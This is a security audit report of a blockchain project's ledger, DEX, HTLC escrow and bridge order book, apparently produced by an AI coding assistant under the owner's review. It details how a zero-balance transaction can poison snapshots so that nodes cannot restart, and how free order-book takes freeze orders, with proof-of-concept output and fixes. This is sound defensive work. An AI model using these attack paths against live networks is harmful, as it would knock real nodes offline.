# Security audit — 2026-12-03 (ledger, DEX, HTLC, bridge order book, node surface)

| | |
| --- | --- |
| **Reviewer** | Cline (AI-assisted review), steered and spot-checked by the project owner |
| **Date** | 2026-12-03 |
| **Target** | commit `8c8e058` (branch `audit-12-3-26`, version `0.55.0`) |
| **Scope** | The transaction/state layer (`src/sccp/chain/{tx,state,block,dex,storage,chain}.py`), the timeout and finality bond paths (`chain/{timeout,finality}.py`), HTLC escrow, the bridge's SCCP leg and order book (`src/sccp/bridge/{orders,eth}.py`, `contracts/EthHtlc.sol`), and the node surface that reaches them (`node/{service,app,abuse}.py`, `node/api/{node,light,defi,chain,ledger}.py`) |
| **Out of scope** | `src/web/**`, `deploy/**`, chess/engine correctness, the economics of bonds and rewards (only their *accounting* is checked), the relay, and the light-client retarget work already covered by `CODE_REVIEW_12_3_26.md` except where this pass re-tested it |
| **Method** | Line-by-line review of every validator/applier pair in `chain/tx.py` against its corresponding `validate_*` in `chain/{timeout,finality}.py`; every balance mutation traced to the check that is supposed to guard it; three proof-of-concept scripts run against this commit (Appendix A), including one that drives the real block-body path and the real SQLite snapshot path; targeted regression runs of the suites the 2026-12-03 fixes named; `ruff`, `ruff format --check`, `mypy`, and the full `pytest` |
| **Baseline** | `ruff check src tests` → `All checks passed!`; `ruff format --check src tests` → `220 files already formatted`; `mypy src` → `Success: no issues found in 102 source files`; `pytest -q` → exit 0 (Section 5 shows the run) |

This pass started from the fee. Every transaction type in `chain/tx.py` splits
into a validator and an applier, and `apply_transaction` opens by debiting
`tx.fee` for every type except an HTLC close (`tx.py:1668-1674`), with a comment
that states the rule the code is relying on:

> An HTLC close may pay its fee from the native amount it releases; the applier
> debits it after crediting the escrow, so a taker who started with no ZQWX can
> still claim. Every other type pays the fee up front.

That is a promise each validator has to keep, and seven of them do not. The
consequence is not a fee leak in the ordinary sense: `Account.__post_init__`
refuses to load a negative balance (`state.py:133-137`), so a transaction that
overdraws its sender makes the *state itself* unloadable. The node writes that
state to the `snapshots` table, and `restore_chain` reads the latest snapshot
unconditionally on every start (`storage.py:349-368` → `service.py:502`). One
block is therefore enough to make every node that adopted it fail to restart —
permanently, because replaying the same blocks reproduces the same negative
balance and the next snapshot writes it down again. That is C-01, and it is the
reason this report adds a **Critical** row to the scale the earlier audits used.

The second finding is the bridge order book. `verify_take` cannot check the
Ethereum leg (a node has no way to see it, and the design says so), so a take
costs nothing but a signature. `OrderBook` never removes a take once stored, and
both `_prune` and `withdraw` treat any stored take as a live swap
(`bridge/orders.py:405-418`, `:476-501`). One free take therefore freezes an
order forever, and a hundred of them consume the node's entire take budget
(`MAX_TAKES = 100`) for as long as the process lives — that is H-02.

The rest is smaller: a deposit has no slippage bound, closed HTLC records are
immortal in the state trie, the order book is mutated from FastAPI's worker
threads without the node's write lock, and one route docstring promises a
balance check that does not exist.

---

## 1. Summary

| ID | Severity | Area | Finding |
| --- | --- | --- | --- |
| C-01 | **Critical** | Ledger / consensus | Seven transaction types never check that the sender can pay `tx.fee`: `unregister` (`tx.py:804-810`), `availability` (`:829-856`), `reveal` (`:859-879`), `remove_liquidity` (`:918-934`), `timeout_dispute` (`timeout.py:261-303`), `slash_evidence` (`timeout.py:411-448`) and `slash_equivocation` (`finality.py:251-297`). `apply_transaction` debits the fee anyway (`:1674`), so an account at balance 0 ends at `-fee`. `Account.__post_init__` then refuses the state (`state.py:137`), `Storage.save_snapshot` has already written it, and `Storage.latest_snapshot` → `restore_chain` → `NodeService.create` (`storage.py:291-300`, `:349-368`, `service.py:502`) make the node refuse to start. The fee is also minted to the miner who includes the transaction (`block.py:1009`, `:1107-1116`), so the attack costs the attacker nothing. Demonstrated for four types end to end, through `apply_block_body` and a real SQLite store. |
| H-02 | **High** | Bridge / order book | `verify_take`/`submit_take` never confirm the ETH leg (`bridge/orders.py:347-372`, `node/service.py:913-940`), and `OrderBook.takes` has no removal path at all — no `pop`, no expiry, no hook from the HTLC claim/refund. A stored take keeps its order alive past expiry (`_prune`, `:405-418`), blocks the maker's cancel (`withdraw`, `:476-501`), refuses every later taker (`take`, `:511-512`), and counts against the process-wide `MAX_TAKES = 100` (`:517-519`). One keypair, no ETH, no ZQWX: freeze a listed order permanently, or spend the whole take budget and stop every new take on that node. Demonstrated. |
| L-03 | Low | DEX | `add_liquidity` has no `min_shares` field (`tx.py:902-915`), and `dex.added_shares` credits `min(by_a, by_b)` — the excess of an imbalanced deposit stays in the pool (`dex.py:63-83`). The docstring names the donation but the transaction gives the depositor no way to bound it, so a visible deposit whose ratio has drifted can be sandwiched by a block producer. |
| L-04 | Low | HTLC / state growth | Closed HTLC records are never removed: `state.htlcs` is in the state trie (`HTLC_LEAF`, `state.py:49`) and no code deletes a claimed or refunded record, so every lock adds a permanent leaf, snapshot entry and `state_root` input. `_validate_htlc_lock` also has no upper bound on `timelock_height` (`tx.py:1060-1072`), unlike the swap deadline, which is capped. |
| L-05 | Low | Node concurrency | `submit_order`, `submit_take` and `cancel_order` do not take `NodeService.write_lock` (`service.py:909-972`), while `OrderBook` mutates `self.takes`/`self.orders` (`bridge/orders.py:519`, `:500`) during iteration from `take_for`/`_prune` (`:469-474`, `:413-418`). FastAPI runs these sync routes in a threadpool, so a concurrent take and cancel can raise `RuntimeError: dictionary changed size during iteration` (a 500) and can race the `MAX_ORDERS`/`MAX_TAKES` checks. |
| I-06 | Info | Node API | Two route docstrings promise checks the book cannot make: `POST /v1/orders` says the node "checks the maker can cover the give side" (`node/api/defi.py:68-72`) and `POST /v1/orders/{order_id}/takes` says it refuses an "unfunded take" (`:81-84`). `submit_take` only checks the timelock margin (`service.py:913-940`). Neither `submit_order` (`service.py:909-912`) nor `verify_order` (`bridge/orders.py:324-345`) looks at any balance, and the book is off-consensus so it cannot. Same class as the 2026-11-29 I-05. |
| I-07 | Info | HTLC | `_validate_htlc_lock` accepts `beneficiary == sender` (`tx.py:1069-1072`), a self-lock that escrows the sender's own funds for two fees and unlocks nothing. Harmless, but it is also the cheapest way to add permanent records under L-04. |

Severity uses the scale the previous audits use, with one addition:

- **Critical** (new here) — a remote party can stop every node on the network, or
  leave the persisted chain in a state the software itself refuses to load.
- **High** — fix before mainnet genesis, or funds/availability are at risk.
- **Medium** — a remote party can make a node or client misbehave, or spend its
  resources, without breaking consensus.
- **Low** — a real defect with a narrow trigger or a bounded loss.
- **Info** — an observation, a hardening note or a documentation mismatch.

C-01 is the only finding in this report that reaches consensus state. Nothing
below lets anyone forge a signature, a block, a proof or a balance; C-01 lets a
valid transaction write a balance the rest of the software considers impossible.


---

## 2. Status of the 2026-12-03 findings

Re-checked against `8c8e058`, the commit that carries the 0.55.0 remediation.
Where the fix has a named test, that test was re-run rather than the change
re-read. IDs in this table are the earlier audits' own, so the `L-04` and
`I-06`/`I-07` entries here are the light-client and header-route items from the
2026-12-03 pass, not this report's findings of the same number.

| Prior | Status | Evidence |
| --- | --- | --- |
| H-01 mainnet never retargets while the light client does | **Fixed** | `chain/difficulty.py:recent_timestamp_window` is the window every caller now truncates to (`block.py:1103`, `miner/block_builder.py:275`, `light/headers.py:313`), and `next_difficulty` raises `StateError` rather than carrying the parent difficulty when the window is short. `tests/unit/test_chain_difficulty.py` and `tests/unit/test_light.py` re-run green. |
| M-02 a state proof can raise `IndexError` out of the trie verifier | **Fixed** | `state_tree.verify` bounds `depth + nbits` before reading a bit and refuses a non-UTF-8 leaf key; `light/proofs.py` bounds `StateProofStep.nbits` at the wire model. `tests/unit/test_state_tree.py` re-run green. |
| M-03 the light-client routes re-hash the whole chain body per request | **Fixed** | `service._body_index` resolves the position item by item and `body_proof` builds one body per request; the proof reads now spend a `read_guard` token, published as `read_rate_per_second`/`read_burst` on `/v1/policy`. `tests/unit/test_api.py` re-run green. |
| L-04 a `200` that is not JSON escapes the transport as `JSONDecodeError` | **Fixed** | `HttpLightTransport._get_json` reads `response.json()` inside its `try`; `LightClient._page` catches `ValidationError` only, so a transport failure is no longer relabelled a page parse. `tests/unit/test_light.py` re-run green. |
| I-05 the protocol doc describes a future-timestamp check the light client does not make | **Fixed** (docs) | `PROTOCOL.md` 14.7 now describes the client's median-time-past rule and names `MAX_FUTURE_SECONDS` as the node's own. |
| I-06 `HeaderChain` keeps every header, forever | **Accepted** | Unchanged by design and documented; not re-reviewed here. |
| I-07 two small dead branches in the header route | **Fixed** | `service.headers` is one slice expression now. |
| I-08 `GET /v1/transactions/{txid}` documents the opposite of what it does | **Fixed** | `TransactionRecord.body` exists and is populated on both the mempool and mined paths (`tests/unit/test_api.py` re-run green). |
| 2026-11-29 H-01 anyone can burn a proof or transaction id | **Fixed** | `node/p2p.py:object_id_of` binds the signature into the id for `proof`/`transaction`/`cancel`, and `GossipCache.forget` (`p2p.py:583-589`) drops the id when application refuses the object. |
| 2026-11-29 M-02 `POST /v1/gossip` bypasses the guard | **Fixed** | The route is `async` and spends a guard token (`node/api/node.py:66-88`); `GOSSIP_CONCURRENCY = 2` has its own limiter (`app.py:75`, `:304`). |
| 2026-11-29 L-03 keyfile KDF cost unbounded | **Fixed** | `KeyfileHeader` bounds `n`, `r`, `p` and `n*r` for both the reader and the writer (`crypto/wallet.py:106-140`). |
| 2026-11-29 L-04 wallet origin serves no CSP / framing header | **Fixed** | `deploy/explorer/nginx.conf:113-115` (`/assets/`) and `:134-136` (the proxied node API). |

Nothing in this window's diff re-opens a closed finding.


---

## 3. Findings

### C-01 (Critical) — Seven transaction types debit a fee the sender never has to pay, and the resulting negative balance is a state no node can load

`apply_transaction` is the single place the network fee is taken
(`chain/tx.py:1668-1674`):

```python
account = state.ensure(tx.sender)
closes_htlc = tx.type in (TxType.HTLC_CLAIM, TxType.HTLC_REFUND)
if not closes_htlc:
    # An HTLC close may pay its fee from the native amount it releases; the
    # applier debits it after crediting the escrow, so a taker who started
    # with no ZQWX can still claim. Every other type pays the fee up front.
    account.balance -= tx.fee
```

"Pays the fee up front" is enforced by the per-type validator, and the standard
tool for it is `_require_balance` (`tx.py:343-349`), which reads
`state.spendable(address)` — for native ZQWX that is exactly
`account.balance` (`state.py:1433-1435`). It is used correctly by
`_require_trade_funds` (`tx.py:352-366`) for `htlc_lock`, `swap`,
`add_liquidity`, `create_pool` and `bridge_lock`, by `timeout.validate_claim`
for the claim bond (`timeout.py:242`), and by `_require_htlc_close_fee` for the
close path (`tx.py:1039-1057`). Seven validators never call it, and never
substitute a check of their own:

| Type | Validator | What it checks instead |
| --- | --- | --- |
| `unregister` | `tx.py:804-810` | registered, not already unbonding |
| `availability` | `tx.py:829-856` | epoch, quota, commitment, registered-until |
| `reveal` | `tx.py:859-879` | commitment, window, preimage |
| `remove_liquidity` | `tx.py:918-934` | pool exists, shares owned |
| `timeout_dispute` | `timeout.py:261-303` | accused seat, window, move signature |
| `slash_evidence` | `timeout.py:411-448` | two receipts for one match, witness signatures |
| `slash_equivocation` | `finality.py:251-297` | two distinct attestations from one seat |

`withdraw_bond` is also on the list of types without a fee check, but it credits
`account.bonded` into `account.balance` before the debit
(`tx.py:1231-1237`), so it cannot overdraw; every type in the table above can.

**What the overdraw does.** An `Account` refuses to exist with a negative
balance (`state.py:133-137`):

```python
for name in ("balance", "immature", "bonded", "nonce"):
    value = getattr(self, name)
    if not isinstance(value, int) or isinstance(value, bool) or value < 0:
        raise StateError(f"account {name} must be a non-negative integer")
```

That check runs when a snapshot is loaded, not when a transaction is applied,
so the two halves of the software disagree: the chain accepts the block, and
the states it goes on to *persist* are ones `State.from_snapshot` will reject.
The path from there is short and has no fallback:

- `Storage.save_snapshot` writes the state JSON at every `snapshot_interval`
  boundary (`node/service.py:1930-1935`).
- `Storage.latest_snapshot` rebuilds the highest snapshot with
  `State.from_snapshot` and converts *any* `ValueError`/`KeyError` into
  `StorageError(f"stored snapshot at height {height} is corrupt: ...")`
  (`storage.py:291-300`). `StateError` is a `ValueError`
  (`errors.py:202`, `:235`), so it is converted.
- `restore_chain` calls `latest_snapshot` unconditionally, before it replays
  anything (`storage.py:349-368`), and `NodeService.create` calls
  `restore_chain` whenever a storage path is given (`service.py:502`).
- Nothing in `src/sccp/cli/**` catches `StorageError`, so the node exits.

Replaying does not help: the replayed state has the same negative balance
(in-memory `State` objects do not run the constructor check), so the next
snapshot height re-writes the poisoned row and the next restart fails again.
The only recovery is `DELETE FROM snapshots WHERE height >= N` by hand, and
even that is temporary — the chain stays poisoned at every later height.


**Why it is reachable by an attacker, and free.** The fee is not lost, it is
*minted*: `apply_block_body` sums `tx.fee` into the block's fee total
(`block.py:1009`, returned at `:1029`) and `connect_block` requires the coinbase
to pay exactly `subsidy + fees` (`block.py:1107-1116`). An unpayable transaction
is therefore a **full-value fee** to the miner who includes it. A rational miner
— including an attacker mining one block of their own — has every incentive to
include it, and the attacker names any fee they like because they never pay it.
`Mempool.add_transaction` runs the same `validate_transaction`
(`mempool.py:251-260`); the only fee rules there are a per-byte policy floor
(`:241-247`) and the protocol minimum (`tx.py:1618-1619`), and a
negative-balance account satisfies both trivially.

Reaching a zero balance with a live registration or pool position is cheap:
register with the minimum bond and spend down to zero, or keep one pool share,
or — for the two slash types — submit the evidence from a brand-new keypair that
has never held anything, because the reporter pays the fee and neither
`timeout.apply_slash` nor `finality.apply_equivocation` credits the reporter
(`timeout.py:450-458`, `finality.py:299-311`). `timeout_dispute` is the same
shape from the other side: the sender is forced to be the *accused*
(`timeout.py:272-273`) and the bond is returned to the *claimant*
(`timeout.py:310`), so the account that pays is never the account that is
credited.

**Blast radius.** Every full node that adopts the block — they all do, because
the block is valid under every rule the validator applies — from the next
snapshot boundary onward. Light clients are unaffected. The chain does not fork:
honest nodes agree on the poisoned state, they simply cannot reload it, and a
node that cannot reload cannot serve or mine.

**Demonstrated.** `poc_free_fee.py` (Appendix A.1) builds one state per driven
type with `balance = 0`, signs the transaction with `fee = DEVNET.min_fee`, and
calls `apply_block_body` — the same function `connect_block` uses, which runs
`validate_transaction` then `apply_transaction` for every body transaction
(`block.py:1000-1009`) — then asks `State.from_snapshot` to round-trip what it
produced:

```
=== withdraw_bond with an empty wallet (withdraw_bond) ===
  balance before .......... 0
  fee ..................... 1000
  validate_transaction .... ACCEPTED
  balance after ........... 999000
  txid .................... 6d7377adc8a7364a...
  snapshot round-trip ..... ok (balance 998000)

=== unregister with an empty wallet (unregister) ===
  balance before .......... 0
  fee ..................... 1000
  validate_transaction .... ACCEPTED
  balance after ........... -1000
  txid .................... 5257c2763b42565a...
  snapshot round-trip ..... RAISES StateError: account balance must be a non-negative integer

=== availability with an empty wallet (availability) ===
  balance before .......... 0
  fee ..................... 1000
  validate_transaction .... ACCEPTED
  balance after ........... -1000
  txid .................... 838858f89e3fb9cc...
  snapshot round-trip ..... RAISES StateError: account balance must be a non-negative integer

=== remove_liquidity with an empty wallet (remove_liquidity) ===
  balance before .......... 0
  validate_transaction .... ACCEPTED
  balance after ........... -1000
  pool still exists ....... False

=== reveal with an empty wallet (reveal) ===
  balance before .......... 0
  validate_transaction .... ACCEPTED
  balance after ........... -1000
```

`withdraw_bond` is the control: it also has no fee check, but it credits the
bond before the debit, so it ends positive and round-trips. The four types the
script drives negative are the defect, and each `snapshot round-trip` line is the
same `State.from_snapshot(state.snapshot())` call `Storage.latest_snapshot`
makes.

The three bond-path validators in the table (`timeout_dispute`, `slash_evidence`,
`slash_equivocation`) are cited rather than driven: reaching one needs a live
timeout claim, a registered seat, or a witness that signed two receipts, and
fabricating that setup would not add to the argument. Each of them returns
without reading any balance, and each one's applier runs after the same
unconditional debit — `timeout.apply_slash` (`timeout.py:450-458`) and
`finality.apply_equivocation` (`finality.py:299-311`) move the *accused*
account's bond and never credit the reporter.

`poc_poisoned_snapshot.py` (Appendix A.2) rebuilds that state and carries it
through the real persistence path — a real `Storage`, a real `snapshots` row,
the same `State.from_snapshot` the node runs on start:

```
balance at height 50 ..... -1000
state root ................ 7bba7909de5d9a15...
latest_snapshot ........... StorageError: stored snapshot at height 50 is corrupt: account balance must be a non-negative integer
restore_chain calls it .... unconditionally (storage.py:351)
callers of restore_chain .. NodeService.create (service.py:502)
```

**Remediation.**

1. Add `_require_balance(state, tx.sender, tx.fee, "the fee")` to each validator
   in the table above (`tx.py:804`, `:829`, `:859`, `:918`;
   `timeout.validate_dispute`, `timeout.validate_slash`,
   `finality.validate_equivocation`). The cleanest shape is a single call in
   `validate_transaction` after the dispatch (`tx.py:1621-1641`), skipped for
   `HTLC_CLAIM`/`HTLC_REFUND` (they keep `_require_htlc_close_fee`), because
   that makes the rule un-forgettable for the next type someone adds.
2. Belt and braces: make `apply_transaction` refuse a fee debit it cannot cover,
   so a future validator that forgets the check produces a rejected block rather
   than an unloadable state.
3. Defence in depth: have `State.from_snapshot` treat a negative balance as
   recoverable (clamp and log) instead of `StorageError`, so one bad historical
   row cannot keep a node down. This is not a substitute for 1.
4. Regression: one test per type asserting `TxFailure.BALANCE` for a sender at
   balance 0, plus one asserting that `apply_block_body` output always
   round-trips through `State.snapshot`/`State.from_snapshot`.


### H-02 (High) — A take that locks no ETH freezes an order forever, and a hundred of them shut a node's order book

The threat model prices a take honestly (`docs/design/THREAT_MODEL.md:128`):

> A taker can still fill an order with a week-long lock; the maker can publish a
> fresh order, and the grief costs the taker real capital for the whole week.

That holds only if a take necessarily locks ETH, and nothing on the SCCP side
can check that it did. `verify_take` validates the taker's address, the shapes
of `hashlock`/`eth_tx_hash`, the ETH timelock against `MAX_ETH_TIMELOCK` and the
taker's own hybrid signature (`bridge/orders.py:347-372`) — no Ethereum lookup,
by design, because a node has no chain to consult. `NodeService.submit_take`
adds the one rule the node *can* apply, that the SCCP leg expires before the ETH
leg by the bridge margin (`service.py:913-940`). Nothing anywhere compares
`eth_tx_hash` to a transaction that exists. So a take costs one hybrid keypair
and one HTTP request.

What makes that a denial of service rather than a nuisance is that a take is
**never removed**. `OrderBook.takes` is a plain dict written once at
`bridge/orders.py:519`; there is no `pop`, no `clear`, no expiry sweep, and no
call from the HTLC/swap paths that could retire one:

```
$ grep -rn "takes.pop\|del self.takes\|takes.clear\|delete_take" src/sccp
(no output)
```

`withdraw`'s own docstring (`orders.py:477-490`) describes the lifecycle that
should have that code:

> A taken order therefore leaves the book exactly two ways, its claim or its
> timelock refund, and it stays readable until one of them happens.

Neither way is implemented, so "until one of them happens" is forever.

Three consequences follow from that single omission:

1. **The maker cannot cancel.** `withdraw` returns `TAKEN` for any order that
   has a take (`orders.py:498-499`), and `cancel_order` turns that into
   `OrderError` (`service.py:955-961`). The published escape hatch — "the maker
   can publish a fresh order" — is available, but the frozen order cannot be
   withdrawn, so it stays in the book.
2. **The order stays listed after it expires.** `_prune` skips any order a take
   names (`orders.py:413-418`), so the book advertises liquidity that no taker
   can use and no maker can retract. Every wallet that sorts by price keeps
   showing it to real takers.
3. **The global take budget is spent.** `MAX_TAKES = 100` counts every stored
   take (`orders.py:44`, `:517-519`), so a hundred free takes — 10 orders from
   each of 10 keypairs, since `MAX_ORDERS_PER_MAKER` is 10 — make the node refuse
   *every* take from then on. New honest orders are still accepted and still
   listed; they simply cannot be taken. The book is in memory, so a restart
   clears it, which is the only recovery and also loses every live order.

There is a fourth effect that depends on client policy rather than this code: if
a maker's wallet locks the ZQWX leg on any take it sees, the same free take also
strands that maker's coins until the SCCP timelock expires. The bridge doc tells
the maker to check the ETH transaction first, so a well-behaved client with an
RPC endpoint is not affected at the *order* level — but the order-book freeze in
1-3 happens regardless of what the maker does.

**Demonstrated.** `poc_order_freeze.py` (Appendix A.3) drives the real
`OrderBook` with real signatures:

```
order 6602c2d3f5f8d8cf... listed: ['6602c2d3f5f8d8cf']
bogus take stored
maker cancel outcome ..... taken
honest take .............. refused: that order already has a taker
listed 1 year later ...... ['6602c2d3f5f8d8cf']
takes still stored ....... 1
take refused after 99 stored: too many takes are pending
takes stored ............. 100
orders still listed ...... 101
late honest take ......... refused: too many takes are pending
late order still listed .. ['78ced37ce87d4081']
```

The last two lines are the important ones: a brand-new, perfectly good order is
accepted, listed, and can never be taken on that node again.

**Remediation.** A take needs a lifetime, and the book needs a way to forget one:

1. Retire takes on a clock. Every take already carries `eth_timelock`
   (`orders.py:87-100`); drop a take from `self.takes` once
   `now >= take.eth_timelock`, in the same `_prune` pass that drops orders, and
   drop an expired order with a *live* take only when the take it names is gone.
   That alone removes the permanent freeze and makes `MAX_TAKES` a bound on
   concurrent swaps instead of a lifetime budget.
2. Retire a take when the swap it names finishes or is refunded. The node
   already indexes HTLCs by hashlock (`state.htlcs`, `service.htlcs`), so a
   claimed or refunded HTLC whose hashlock equals `take.hashlock` is a
   definitive "this swap is over" signal. The block-ingest path is the natural
   place (`service._ingest_block`).
3. If the environment has `eth_rpc_url` configured (the bridge config already
   carries one, `bridge/config.py:55`), have `submit_take` confirm that
   `eth_tx_hash` is a `Locked` event for this hashlock, this amount and this
   beneficiary, and refuse a take that names nothing. This is the only way to
   restore the threat model's "costs the taker real capital" claim; without it,
   document the take as an unauthenticated hint.
4. Cap takes per taker as well as globally (`MAX_TAKES_PER_TAKER`), so one
   keypair cannot spend the whole book's budget.
5. Regression: a test that a take older than its `eth_timelock` no longer blocks
   `withdraw` or `take`, and a test that `MAX_TAKES` is reached and then
   recovered without restarting the node.


### L-03 (Low) — A liquidity deposit has no slippage bound, so a drifted ratio donates to the pool and can be sandwiched

`_validate_add_liquidity` reads exactly two amounts (`tx.py:902-915`) and
`ALLOWED[TxType.ADD_LIQUIDITY]` accepts only `pool_id`, `amount_a`, `amount_b`
(`tx.py:427`), so a depositor cannot say "mint at least N shares".
`dex.added_shares` then credits the *scarcer* side:

```python
by_a = amount_a * total_shares // reserve_a
by_b = amount_b * total_shares // reserve_b
return min(by_a, by_b)          # dex.py:81-83
```

The value of the excess side stays in the pool for the existing shareholders,
which the docstring states plainly (`dex.py:70-76`) — the chain cannot refund it
without a second transfer. The gap is that the transaction offers no way to
*refuse* the trade. A wallet that pre-fills the ratio from a recent read is
correct at build time and wrong at inclusion time, and the two moments are far
apart: the swap path is protected by commit-reveal precisely because the mempool
is public, while `add_liquidity` is a plain transaction whose two amounts are
visible before it is mined. A block producer (or anyone who can move the pool
price between the two blocks) can shift the reserves, include the deposit, and
collect the donation as the only other LP.

Bounded by the deposit size and by the attacker being the block producer or
lucky in ordering, hence **Low**, but it is the one DEX path without the
protection its siblings have.

**Remediation.** Add `min_shares` to `ALLOWED[TxType.ADD_LIQUIDITY]`, require
`dex.added_shares(...) >= min_shares` in the validator, and have the wallet fill
it from the reserve ratio with a tolerance. `swap_commitment` already models
the same idea (`min_amount_out`), so the field name and the check should match.

---

### L-04 (Low) — Closed HTLC records are immortal in the state trie, and a lock may name any future height

`state.htlcs` is part of consensus state: `HTLC_LEAF = "htlc:"` (`state.py:49`)
is the trie prefix, `HtlcRecord` carries `status`, `closing_height` and
`preimage` for both closed states (`state.py:496-552`), and `State.snapshot`
serialises the map. Nothing ever deletes a record:

```
$ grep -rn "htlcs.pop\|del state.htlcs\|htlcs.clear" src/sccp/chain
(no output)
```

`_apply_htlc_claim` and `_apply_htlc_refund` set a status and stop
(`tx.py:1514-1530`). So each lock leaves a leaf, a snapshot entry and one more
input to every `state_root` for the life of the chain, and every node's snapshot
JSON grows with it. The cost of adding one is one `htlc_lock` transaction and
one refund — a real fee, so this is bloat at a price, not free amplification;
`beneficiary == sender` (I-07) is the cheapest possible form of it, and C-01
makes even the fee optional.

`_validate_htlc_lock` also bounds `timelock_height` only from below:

```python
timelock = _field_int(tx.payload, "timelock_height")
if timelock <= height:      # tx.py:1063-1068
    _fail(TxFailure.WINDOW, ...)
```

A lock may therefore name a height no one will reach. Funds are not lost — the
beneficiary can claim with the preimage at any time — but the record is
un-collectable in practice, and the swap path caps its equivalent deadline, so
the two are inconsistent.

**Remediation.** Bound `timelock_height` at `height + MAX_SWAP_DEADLINE_BLOCKS`
(or a dedicated `MAX_HTLC_BLOCKS`), and prune closed records after a retention
height — an accumulator over closed HTLC ids would keep the audit trail without
keeping every leaf.


---

### L-05 (Low) — The order book is mutated from FastAPI worker threads without the node's write lock

`NodeService.write_lock` is a `threading.RLock` (`service.py:426`) and every
consensus write takes it: `submit_transaction` (`:1838`), `faucet_request`
(`:1846`), `announce_proof` (`:1861`), `submit_finality_attestation` (`:716`),
`ingest_block` (`:1877`). The bridge book is the exception: `submit_order`
(`:909`), `submit_take` (`:914`) and `cancel_order` (`:940`) are plain methods
with no lock, and their routes are sync `def`s
(`node/api/defi.py:67`, `:78`, `:90`), so FastAPI runs them in its threadpool,
several at once.

Two effects, both off-consensus:

- `OrderBook.take` writes `self.takes[digest]` (`orders.py:519`) while
  `take_for` iterates `self.takes.values()` (`:469-474`) and `_prune` walks
  `self.orders.items()` (`:413-418`) from another request. A dict mutated while
  it is being iterated raises `RuntimeError: dictionary changed size during
  iteration`, which surfaces as a 500 on an unrelated request.
- The `len(self.orders) >= MAX_ORDERS` and `len(self.takes) >= MAX_TAKES` checks
  (`:426`, `:517`) are read-then-write sequences, so the caps can be exceeded by
  the number of concurrent admissions.

In-memory and self-healing (a restart rebuilds the book), no funds at stake —
**Low**.

**Remediation.** One `self.write_lock` around the three service methods, or a
dedicated `orders_lock` so bridge traffic never contends with block ingestion,
which is what every other mutator already does.

---

### I-06 (Info) — Two order-book routes promise funding checks the book cannot make

The route docstring (`node/api/defi.py:68-72`) says:

> The order carries its maker's signature over the canonical body; the node
> re-verifies it, checks the maker can cover the give side and returns the
> stored order id.

`submit_order` calls `OrderBook.add` → `verify_order`, which checks the network,
both addresses, the amounts, the expiry and the signature
(`bridge/orders.py:324-345`) — never a balance. It could not: the book is off
consensus and holds no chain state. The give side is covered by the maker's
`bridge_lock` on the SCCP leg, which is where the funds are actually committed.
The sibling route has the same shape: `POST /v1/orders/{order_id}/takes`
documents refusing "a mismatched or unfunded take"
(`node/api/defi.py:81-84`), and the only funding question `submit_take` can ask
is the timelock margin (`service.py:913-940`) — the ETH leg is H-02. This is the
same class of mismatch as the 2026-11-29 I-05, and it is published in the
OpenAPI page, so the prose is worth correcting.

---

### I-07 (Info) — An HTLC may name its own sender as beneficiary

`_validate_htlc_lock` checks the beneficiary is a valid address (`tx.py:1069`)
and `_field_address` accepts the sender. The result is an escrow that pays two
fees and unlocks nothing: harmless, and also the cheapest way to add a permanent
record to the trie (L-04). A `beneficiary != sender` rule would remove both.


---

## 4. Reviewed and found sound

The window's scope was the whole consensus path plus the bridge, so most of what
I read did not produce a finding. Recording it is as important as recording the
defects: it is the evidence that the absence of a finding is a judgement, not an
omission.

**Transaction admission.** `validate_transaction` (`tx.py:1562-1648`) fixes the
order of checks deliberately and the order is right: network, sender address,
canonical payload, **signature before nonce** (`:1603-1604`, so a forger cannot
probe which nonces are free), nonce equality rather than `>=` (`:1607-1616`),
the protocol fee minimum, the per-type validator, the size cap, and the
first-use public-key reveal (`:1647-1648`). Payload validation is a closed set —
`_check_unknown_keys` against `ALLOWED[tx.type]` — so a new field cannot be
smuggled past a validator that does not know it. Every integer, address, digest
and amount goes through a typed `_field_*` helper. Signature recovery is by
address, and a key that does not hash to the sender is rejected rather than
ignored.

**Block assembly and connection.** The DEX clearing price is computed once per
pool per block, before any transaction is applied (`block.py:995-1009`), so the
fill a swap receives cannot depend on its position in the block — a subtle and
correct design choice that most AMM-in-a-blockchain designs get wrong. The
coinbase must equal `subsidy + fees` exactly (`:1107-1116`), and both the
subsidy and the variant rewards are recomputed from the parent state rather than
read from the header (`:1105`, `:1107`). Nothing a miner claims is taken on
trust.

**State determinism.** `State.snapshot` sorts every map it serialises
(`state.py:1519-1620`), so two nodes that applied the same blocks produce
byte-identical JSON and the same trie root. That is what makes the snapshot
cache safe to compare against a replay, and `restore_chain` does compare them
(`storage.py:355-359`) instead of trusting the cache. The one place the sort
would not help — a value that cannot be persisted at all — is C-01.

**HTLC and swap rules.** `_require_htlc_close_fee` (`tx.py:1039-1057`) gets the
asymmetric rule right: a native close may pay from the amount it releases, a
token close may not, because a token close pays a native fee it cannot earn.
`MAX_SWAP_DEADLINE_BLOCKS` bounds both the swap `deadline` and the commit
`expires` (`tx.py:954`, `:1024`), and the commit-reveal path checks
`min_amount_out` against the block's clearing price, which is the correct
protection for a public mempool. The two gaps around this area are L-03 (the
deposit path has no equivalent) and L-04 (the lock deadline is unbounded).

**Finality.** `validate_equivocation` (`finality.py:251-297`) re-verifies both
attestations against the seat's registered key under `Domain.CHECKPOINT` and
requires the same signer, the same height and two *different* block hashes
before any bond moves; the burn then happens in `apply_equivocation`, not in the
validator. Evidence is therefore worth exactly what it proves.

**Bridge, off-chain half.** `verify_order`/`verify_take`/`verify_cancel` bind
every signed object to the network, the addresses, a nonce and an expiry, and
`_require_key_and_signature` binds the key to the SCCP address that the object
names (`bridge/orders.py:317-390`). The 2026-11-29 H-01 fix is what makes the
gossip ids safe: `object_id_of` covers the signature, so a relayer cannot burn
an id it did not author. The one thing the node cannot check — that a take's ETH
leg exists — is H-02.

**Bridge, on-chain half.** `EthHtlc.claim` and `EthHtlc.refund` both check the
closed flags first, write them before the value transfer, and use
`payable(...).call{value:}`, with no external call before the state change —
checks-effects-interactions, so no re-entrancy (`contracts/EthHtlc.sol:103-132`).
`claim` requires the sha256 preimage and a live timelock; `refund` requires the
depositor and an expired one. `receive()` reverts, so stray ETH cannot be
attributed to a lock it did not come from (`:140`).

**Node surface.** The `POST` routes that touch consensus take `write_lock`, the
light-client read routes spend `read_guard` tokens, and the gossip route has its
own semaphore. The exception is the order book (L-05). `abuse.py` bounds the
per-peer request rate and the guard sizes are published on `/v1/policy`, so a
client can discover the limits it is being held to.


---

## 5. Tooling and test baseline

Run at `8c8e058`, in the repository's `.venv` (pytest 9.2.0, ruff 0.17.4,
mypy 2.4.1 on CPython 3.13):

| Command | Result |
| --- | --- |
